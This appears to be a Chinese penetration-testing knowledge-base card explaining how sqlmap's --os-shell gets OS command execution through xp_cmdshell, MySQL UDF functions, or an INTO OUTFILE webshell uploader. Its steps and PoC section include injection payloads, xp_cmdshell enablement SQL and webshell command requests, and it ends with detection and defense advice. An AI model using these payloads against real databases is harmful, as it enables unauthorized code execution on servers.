---
id: web-generic-sqli-sqlmap-os-shell-dbms-channel-principle
title: sqlmap --os-shell 命令执行原理：按 DBMS 分流 xp_cmdshell / UDF / INTO OUTFILE 上传马，前置权限与失败条件
type: scenario
domain: web
path: web/generic/sqli
technique: sqlmap-os-shell-dbms-channels
tags:
- sqli
- sqlmap
- os-shell
- mysql
- mssql
- postgresql
- udf
- xp-cmdshell
- into-outfile
- webshell
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1001
  verified_at: '2026-11-22T02:11:47+08:00'
  notes: 7537缺content.md，已直接抓取xz文章页提取article-body全文核对，并读图01-13,17-24（21张）。确认：注入场景INTO OUTFILE上传器马+POST命令马+del删除、MSSQL pymssql下RECONFIGURE报CONFIG statement cannot be used inside a user transaction致自动开启失败、Navicat手动sp_configure后可os-shell、sqlmapoutput表SQL（图20/21）、MySQL直连UDF上传lib_mysqludf_sys类库并创建sys_exec/sys_eval均一致。小问题：图18/19 whoami实为nt authority\network service，卡片原写nt authority\system（2026-11-22已修正为network service）；一句话结论MySQL/PostgreSQL用UDF沿袭原文表述，原理第7条已注明COPY FROM PROGRAM为变体且非本文实测；PoC未实测
url: /docs/web/generic/sqli/web-generic-sqli-sqlmap-os-shell-dbms-channel-principle/
draft: false
kb_aliases:
- os-shell 原理
- sqlmap os-shell
- sys_exec sys_eval
- xp_cmdshell 命令执行
- INTO OUTFILE 上传马
- MySQL UDF 提权
- sqlmapoutput 表
---

## 一句话结论

sqlmap 的 `--os-shell` 本质是按后端 DBMS 的能力选择一条命令执行通道：MSSQL 用 `xp_cmdshell`（要求 sa/sysadmin，可 `sp_configure` 开启，输出写进 sqlmap 自建的 `sqlmapoutput` 表）；MySQL/PostgreSQL 用 UDF（上传 `lib_mysqludf_sys` 类共享库并创建 `sys_exec`/`sys_eval`）；Web 注入场景下 MySQL 还可以在 `secure_file_priv` 允许时用 `INTO OUTFILE` 往 Web 目录写一个上传器马，再由它上传命令马执行，退出时删除。

## 原理

- **共同前提**：注入点或数据库直连账号具备高权限——MSSQL 需要 `sysadmin`/sa，MySQL 需要 DBA/`FILE` 权限且 `secure_file_priv` 为空或包含可写目录，写 Web 目录需要数据库进程对目录有写权限；否则 os-shell 只能探测、不能落地命令。
- **MSSQL：xp_cmdshell**：`xp_cmdshell` 是 SQL Server 的扩展存储过程，自 2005 起默认关闭。sqlmap 连接后先确认 DBMS 类型、执行 `select IS_SRVROLEMEMBER('sysadmin')` 判断是否 sa，再尝试 `EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;` 开启。执行命令时 sqlmap 会先建 `CREATE TABLE sqlmapoutput(id INT PRIMARY KEY IDENTITY, data VARCHAR(4000))`，把用户命令与 `ping -n 10 127.0.0.1`、`echo 1` 等前置探测一起用 `EXEC master..xp_cmdshell` 执行，再把输出插入/读回 `sqlmapoutput`，从而在 SQL 通道里拿到命令回显。
- **MSSQL 开启失败的常见原因**：原文 sqlmap 1.4.6.12 通过 pymssql 执行 `RECONFIGURE` 时报 `CONFIG statement cannot be used inside a user transaction`（pymssql 驱动把语句放在事务里），导致自动开启 xp_cmdshell 失败；此时需用 Navicat/SSMS 等工具手动开启，或先确认 `select count(*) from master.dbo.sysobjects where xtype='x' and name='xp_cmdshell'` 是否存在。
- **MySQL UDF**：sqlmap 先查版本与 DBA 权限，检查 `sys_exec`/`sys_eval` 是否已存在；不存在则把对应架构的共享库（Windows DLL / Linux so）上传到插件目录（5.1 之后需要可写的 `lib/plugin`），再 `CREATE FUNCTION sys_exec RETURNS INT SONAME '<lib>'`，之后用 `SELECT sys_exec('whoami')` 一类语句执行命令；退出时默认 `DROP FUNCTION` 清理。
- **MySQL Web 注入：INTO OUTFILE 上传器马**：sqlmap 先探测 Web 语言与站点绝对路径（如 `C:\phpstudy_pro\WWW`），然后构造注入语句把上传器代码十六进制化后写入：`... LIMIT 0,1 INTO OUTFILE '<webroot>/tmpXXXX.php' LINES TERMINATED BY 0x<hex>`。该文件是一个文件上传器；sqlmap 再 POST 一个命令马（PHP `system($_GET['cmd'])`）到上传器，之后用 `GET /tmpYYYY.php?cmd=whoami` 执行命令，退出时 `cmd=del /F /Q <path>` 删除两个文件。
- **为什么用上传器而不是直接写命令马**：直接 OUTFILE 写命令马会被 `secure_file_priv`、转义、路径长度/内容限制卡住；上传器只需要成功写一次，后续上传内容走 HTTP 文件上传，不受 SQL 语句长度与转义限制，也便于换不同语言的 shell。
- **PostgreSQL**：原文把 PostgreSQL 与 MySQL 并列为 UDF 通道（上传包含 `sys_exec`/`sys_eval` 的二进制库）；`COPY ... FROM PROGRAM` 是另一种数据库原生命令执行通道（变体，见既有 asmx/SOAP 卡），并非本文实测内容。

## 触发条件

- 存在可用的 SQL 注入（布尔/报错/时间/UNION 任一）或可直接连接数据库；账号具备 DBA/`FILE`（MySQL）或 `sysadmin`（MSSQL）权限。
- MySQL Web 注入链：`secure_file_priv` 为空或指向可写目录；数据库进程对 Web 根目录有写权限；已知 Web 可访问绝对路径；Web 中间件会解析写入的脚本后缀。
- MSSQL 直连链：数据库允许外连（1433 可达）、账号为 sa/sysadmin、`xp_cmdshell` 可被开启（未被策略禁用）；sqlmap 直连需要 `pymssql` 驱动。
- 目标未禁用危险函数/未做数据库审计；Web 目录未设置只读或脚本写入监控。
- 失败条件：MySQL `secure_file_priv` 指向不可写路径、无 FILE 权限、Web 目录不可写、后缀不解析；MSSQL 非 sysadmin、xp_cmdshell 无法开启、驱动事务导致 `RECONFIGURE` 失败。

## 利用步骤

1. 确认注入或数据库直连可用，识别 DBMS 类型与版本，判断当前账号权限（`IS_SRVROLEMEMBER('sysadmin')`、MySQL DBA/FILE）。
2. MSSQL：尝试开启 `xp_cmdshell`；若 sqlmap 自动开启失败，用外部工具执行 `sp_configure` 两条语句并 `RECONFIGURE`，或确认扩展存储过程存在。
3. MySQL UDF：确认插件目录可写，上传对应架构共享库，`CREATE FUNCTION sys_exec ... SONAME`，用 `sys_exec`/`sys_eval` 执行命令，结束后 `DROP FUNCTION`。
4. MySQL Web 注入：给出 Web 根绝对路径，让 sqlmap 用 `INTO OUTFILE` 写上传器马；通过上传器投递命令马；用命令参数执行系统命令；退出时删除落盘文件。
5. PostgreSQL：通过 UDF（`sys_exec`/`sys_eval`）或 `COPY ... FROM PROGRAM` 执行命令（本文实测仅 MySQL/MSSQL）。
6. 验证：MSSQL 看 `sqlmapoutput` 表回显的 `whoami`；MySQL 看 `GET /shell.php?cmd=whoami` 响应（原文返回 `nt authority\network service` / `2012r2\administrator` 等）。

## PoC

MSSQL 手动开启并用 os-shell 回显：

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC master..xp_cmdshell 'whoami';
-- sqlmap 内部：CREATE TABLE sqlmapoutput(id INT PRIMARY KEY IDENTITY, data VARCHAR(4000));
-- 再 EXEC master..xp_cmdshell '<command>' 并把输出写入/读回该表
```

MySQL UDF：

```sql
CREATE FUNCTION sys_exec RETURNS INT SONAME 'lib_mysqludf_sys.dll';
SELECT sys_exec('whoami');
```

MySQL Web 注入写上传器（原文流量，十六进制内容省略）：

```sql
-9627' OR 5516=5516 LIMIT 0,1 INTO OUTFILE 'C:/phpstudy_pro/WWW/tmpXXXX.php'
LINES TERMINATED BY 0x3c3f706870...   -- 上传器 PHP 代码的 hex
```

随后：

```http
POST /tmpXXXX.php   (multipart，uploadDir=C:\phpstudy_pro\WWW，file=命令马)
GET  /tmpYYYY.php?cmd=whoami
GET  /tmpYYYY.php?cmd=del /F /Q C:\phpstudy_pro\WWW\tmpYYYY.php
```

## 变体与关联

- **注入场景 vs 直连场景**：注入场景的 os-shell 依赖 Web 写文件（INTO OUTFILE + 上传器），直连场景可直接用数据库原生命令执行（xp_cmdshell/UDF），不依赖 Web 目录。
- **DBMS 通道变体**：MSSQL 还可走 OLE Automation（`sp_OACreate`/`sp_OAMethod`，原文测试环境默认关闭）；PostgreSQL 走 `COPY ... FROM PROGRAM`；MySQL 还可 `general_log` 写马、`LOAD_FILE` 读文件等。
- **既有卡关联**：`web-generic-sqli-asmx-soap-param-sqlmap-os-shell`（SOAP 注入 + sqlmap -r 落到 PostgreSQL `COPY FROM PROGRAM`）；`web-generic-sqli-error-path-disclosure-sqlmap-os-shell-jsp`（Tomcat 报错泄露路径后 MySQL os-shell 写 JSP 上传器）；`pentest-c2-os-shell-echo-chunked-certutil-decode-payload-drop`（os-shell 下用 echo 分块+ certutil 投递 C2）。本卡补的是 os-shell 的按 DBMS 分通道原理与失败条件。
- **工具版本差异**：原文 sqlmap 1.4.6.12/2020 年，pymssql 事务问题与 `secure_file_priv` 默认值随版本/环境变化，实际以目标数据库配置为准。

## 检测与防御

- **数据库审计**：监控 `sp_configure 'xp_cmdshell'`、`RECONFIGURE`、`xp_cmdshell` 执行、`CREATE FUNCTION ... SONAME`、`DROP FUNCTION`、`INTO OUTFILE`、`COPY ... FROM PROGRAM` 等高危语句；MSSQL 默认事件/扩展事件与 MySQL general log 可覆盖。
- **权限最小化**：应用数据库账号禁止 DBA/FILE/sysadmin；`secure_file_priv` 指向专用不可写/空目录；`xp_cmdshell` 保持禁用并用策略锁定；插件目录不可写。
- **Web 侧**：Web 根目录只读或禁止脚本写入（OpenResty/nginx 权限、PHP open_basedir），监控 Web 目录新增 `.php/.jsp` 文件；WAF 拦截 `INTO OUTFILE`、`LINES TERMINATED BY`、`xp_cmdshell` 等 SQL 特征。
- **主机侧**：监控数据库进程写 Web 目录、Web 目录出现随机命名脚本、`sqlmapoutput` 表创建；EDR 对数据库进程子进程（xp_cmdshell 产生的 cmd.exe）告警。
- **应急**：发现 os-shell 后清理落盘马与 `sqlmapoutput` 表、`sys_exec/sys_eval` 函数，排查同源注入点与账号权限。
